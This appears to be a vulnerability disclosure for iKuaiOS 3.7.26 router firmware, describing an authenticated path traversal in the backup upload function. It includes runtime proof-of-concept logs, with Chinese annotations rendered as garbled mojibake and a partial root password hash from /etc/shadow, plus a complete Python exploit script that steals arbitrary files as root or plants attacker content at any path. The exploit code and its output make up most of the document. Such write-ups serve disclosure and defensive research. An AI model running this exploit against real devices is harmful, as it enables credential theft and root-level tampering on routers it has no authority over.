# iKuaiOS 3.7.26 â backup upload path traversal, root arbitrary read/write (CAN-2026-2045957)

## Description (as submitted to MITRE)

iKuaiOS 3.7.26 Build202609111743: the backup FUNCAPI upload() only checks srcfile/dstfile for emptiness, then executes mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile" with no path validation. Both directions traverse: srcfile=../../../etc/shadow moves the shadow file into the backup dir and backup EXPORT + /Action/download serves it back (root arbitrary read â /etc/shadow exfiltrated at runtime, 212 bytes plaintext); dstfile=../../../tmp/... plants attacker-controlled content anywhere as root. Runtime three-state PoC. Vendor notified 2026-11-30.

---

## Runtime PoC evidence

```
=== iKuai 3.7.26 Build202609111743 â backup upload() è·¯å¾éå ä»»ææä»¶è¯»/å/å  (2026-11-30 åæ¨) ===

[ç¯å¢] ikuai_qemu å®¹å¨ï¼æ­£ç 3.7.26 x64 éå QEMU å¼å¯¼ï¼ï¼admin ä¼è¯ã

[S-A] srcfile éå â ä»»ææä»¶è¯»ï¼/etc/shadow è¢«çªï¼
POST /Action/call {"func_name":"backup","action":"upload",
  "param":{"srcfile":"../../../etc/shadow","dstfile":"shadow_steal.bak"}}
  -> {"Result":30000,"ErrMsg":"Success"}        ï¼-f å¤ /tmp/iktmp/import/../../etc/shadow å­å¨ âï¼
POST /Action/call {"func_name":"backup","action":"EXPORT","param":{"srcfile":"shadow_steal.bak"}}
  -> {"Result":30000,"ErrMsg":"Success","Filename":"shadow_steal.bak"}
GET  /Action/download?filename=shadow_steal.bak   ï¼å¸¦ admin ä¼è¯ï¼
  -> 200, 212 bytes, åå®¹ = "root:$1$9.EU8ItY$z4EfK4vQ.tIaWfa8OR6HS1:17857:0:99999:7:::..."
  â root åå¸æ´ä¸ª /etc/shadow ææåä¼  âï¼EXPORT å¯¹é create çæçæä»¶ä¸å å¯ç´åºï¼

[S-B] dstfile éå â ä»»ææä»¶åï¼åæ§åå®¹è½ä»»æè·¯å¾ï¼
POST /Action/upload (multipart å­æ®µå=evil.txt, åå®¹="PWNED-CONTENT-ROOT-WRITE-PROOF")  -> 10000
POST /Action/call {"func_name":"backup","action":"upload",
  "param":{"srcfile":"evil.txt","dstfile":"../../../tmp/moved_pwn"}}
  -> {"Result":30000,"ErrMsg":"Success"}
äºå shell: cat /tmp/moved_pwn -> "PWNED-CONTENT-ROOT-WRITE-PROOF"  â åæ§åå®¹ä»¥ root è½å°ä»»æè·¯å¾ â

[S0 å¯¹ç§] upload æ éå {srcfile:"normal.txt"} â æ­£å¸¸èµ° IMPORTâBAK æµç¨;
  æªç»å½ â 10014 no login authenticationï¼post-auth ç¡®è®¤ï¼
[éå¸¦] rm -f "$IK_DIR_IMPORT/$srcfile"ï¼åå½æ°éæµåæ¯ï¼åæ ·å¯éåå é¤ã

[æ ¹å ] /usr/ikuai/function/backupï¼bash FUNCAPIï¼:
  upload(){
    check_varl 'dstfile != "" and != "default"' 'srcfile != ""' || exit 1   â åªæ¥ç©º/default
    if [ ! -f "$IK_DIR_IMPORT/$srcfile" ];then ...
    mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile" }                  â æ è·¯å¾æ ¡éª
  æ¡æ¶é»ååä¸æ¦ . ä¸ / â ../../ ç´è¾¾ä»»æè·¯å¾ï¼ä¸ finding04 åä¸ç³»ç»æ§ç¼ºé·ï¼FUNCAPI åæ°é¶æ ¡éªï¼ã

[å½±å]
  è¯»: /etc/shadowï¼root åå¸ï¼ã/etc/mnt/ikuai/config.dbï¼å¨ééç½®å« PPPoE/DDNS/ç¨æ·å­æ®ï¼
  å: åæ§åå®¹è¦çä»»æå¯åè·¯å¾ï¼/tmpã/etc/logã/etc/mnt/* ç­ï¼â éç½®ç ´å/æä¹ååé¨
  å : ä»»ææä»¶å é¤ï¼rm -f åæ¯ï¼

[æ¥é] CVE-2026-78799ï¼ç¬¼ç»æ ç«¯ç¹ï¼+ 28075ï¼ä¸è½½ï¼/40469ï¼proxy SSRFï¼/34849ï¼ActionLoginï¼åä¸æ
  æ¬ sinkï¼backup upload ç srcfile/dstfile éåï¼ã
```

## PoC script

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 Build202609111743 - Authenticated root arbitrary file read/write
=======================================================================================
func_name=backup, action=upload: "srcfile" and "dstfile" are only checked for
emptiness (and dstfile != "default") and then used as

    mv "$IK_DIR_IMPORT/$srcfile" "$IK_DIR_BAK/$dstfile"

with NO path validation.  Both directions traverse:

  * srcfile=../../../etc/shadow            -> shadow is MOVED into the backup dir,
     which backup EXPORT + GET /Action/download then serves back to the caller
     (plaintext arbitrary root file READ; /etc/shadow runtime-verified).
  * dstfile=../../../tmp/anywhere          -> a previously uploaded import file
     (attacker-controlled content) lands at ANY path as root (arbitrary WRITE;
     runtime-verified).

Precondition: an authenticated admin session (all backup actions return
10014 "no login authentication" otherwise).  The framework parameter blacklist
blocks $ ; | & ' " space \\n \\r backtick backslash but NOT "." or "/".

Stdlib only. Use only against devices you are authorized to test.
"""
import argparse
import hashlib
import http.cookiejar
import ipaddress
import json
import sys
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def main():
    ap = argparse.ArgumentParser(description="iKuai 3.7.26 backup upload() traversal")
    ap.add_argument("--target", required=True, help="http://host[:port]")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--mode", choices=["read", "write"], default="read")
    ap.add_argument("--remote-src", default="../../../etc/shadow",
                    help="READ mode: file to steal (relative to /tmp/iktmp/import)")
    ap.add_argument("--store-name", default="shadow_steal.bak",
                    help="READ mode: name under the backup dir")
    ap.add_argument("--local-file", default=None,
                    help="WRITE mode: local file whose content to plant")
    ap.add_argument("--remote-dst", default="../../../tmp/moved_pwn",
                    help="WRITE mode: destination path on the device")
    ap.add_argument("--authorized", action="store_true")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        sys.exit("[!] target is not private/loopback; rerun with --authorized only if you "
                 "have explicit permission to test this host.")

    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    def post_json(path: str, obj) -> bytes:
        req = urllib.request.Request(args.target.rstrip("/") + path,
                                     data=json.dumps(obj).encode(),
                                     headers={"Content-Type": "application/json"})
        return op.open(req, timeout=15).read()

    print("[1] login ->", post_json("/Action/login",
          {"username": args.user, "passwd": hashlib.md5(args.password.encode()).hexdigest(),
           "remember": False})[:60])

    if args.mode == "read":
        print("[2] upload(traversal src) ->", post_json("/Action/call", {
            "func_name": "backup", "action": "upload",
            "param": {"srcfile": args.remote_src, "dstfile": args.store_name}})[:80])
        print("[3] EXPORT ->", post_json("/Action/call", {
            "func_name": "backup", "action": "EXPORT",
            "param": {"srcfile": args.store_name}})[:100])
        r = op.open(urllib.request.Request(
            args.target.rstrip("/") + "/Action/download?filename=" + args.store_name), timeout=20)
        data = r.read()
        print("[4] download ->", r.status, len(data), "bytes")
        sys.stdout.write(data[:400].decode("utf-8", "replace"))
    else:
        if not args.local_file:
            sys.exit("[!] --local-file required for write mode")
        content = open(args.local_file, "rb").read()
        boundary = "----ikpocwrite"
        parts = [("--%s\r\n" % boundary).encode(),
                 ('Content-Disposition: form-data; name="plant.txt"; filename="plant.txt"\r\n\r\n').encode(),
                 content, ("\r\n--%s--\r\n" % boundary).encode()]
        body = b"".join(parts)
        req = urllib.request.Request(args.target.rstrip("/") + "/Action/upload", data=body,
                                     headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
        print("[2] upload(import) ->", op.open(req, timeout=15).read()[:60])
        print("[3] upload(move traversal) ->", post_json("/Action/call", {
            "func_name": "backup", "action": "upload",
            "param": {"srcfile": "plant.txt", "dstfile": args.remote_dst}})[:80])
        print("[*] verify: %s on the device now contains the planted content." % args.remote_dst)


if __name__ == "__main__":
    main()
```
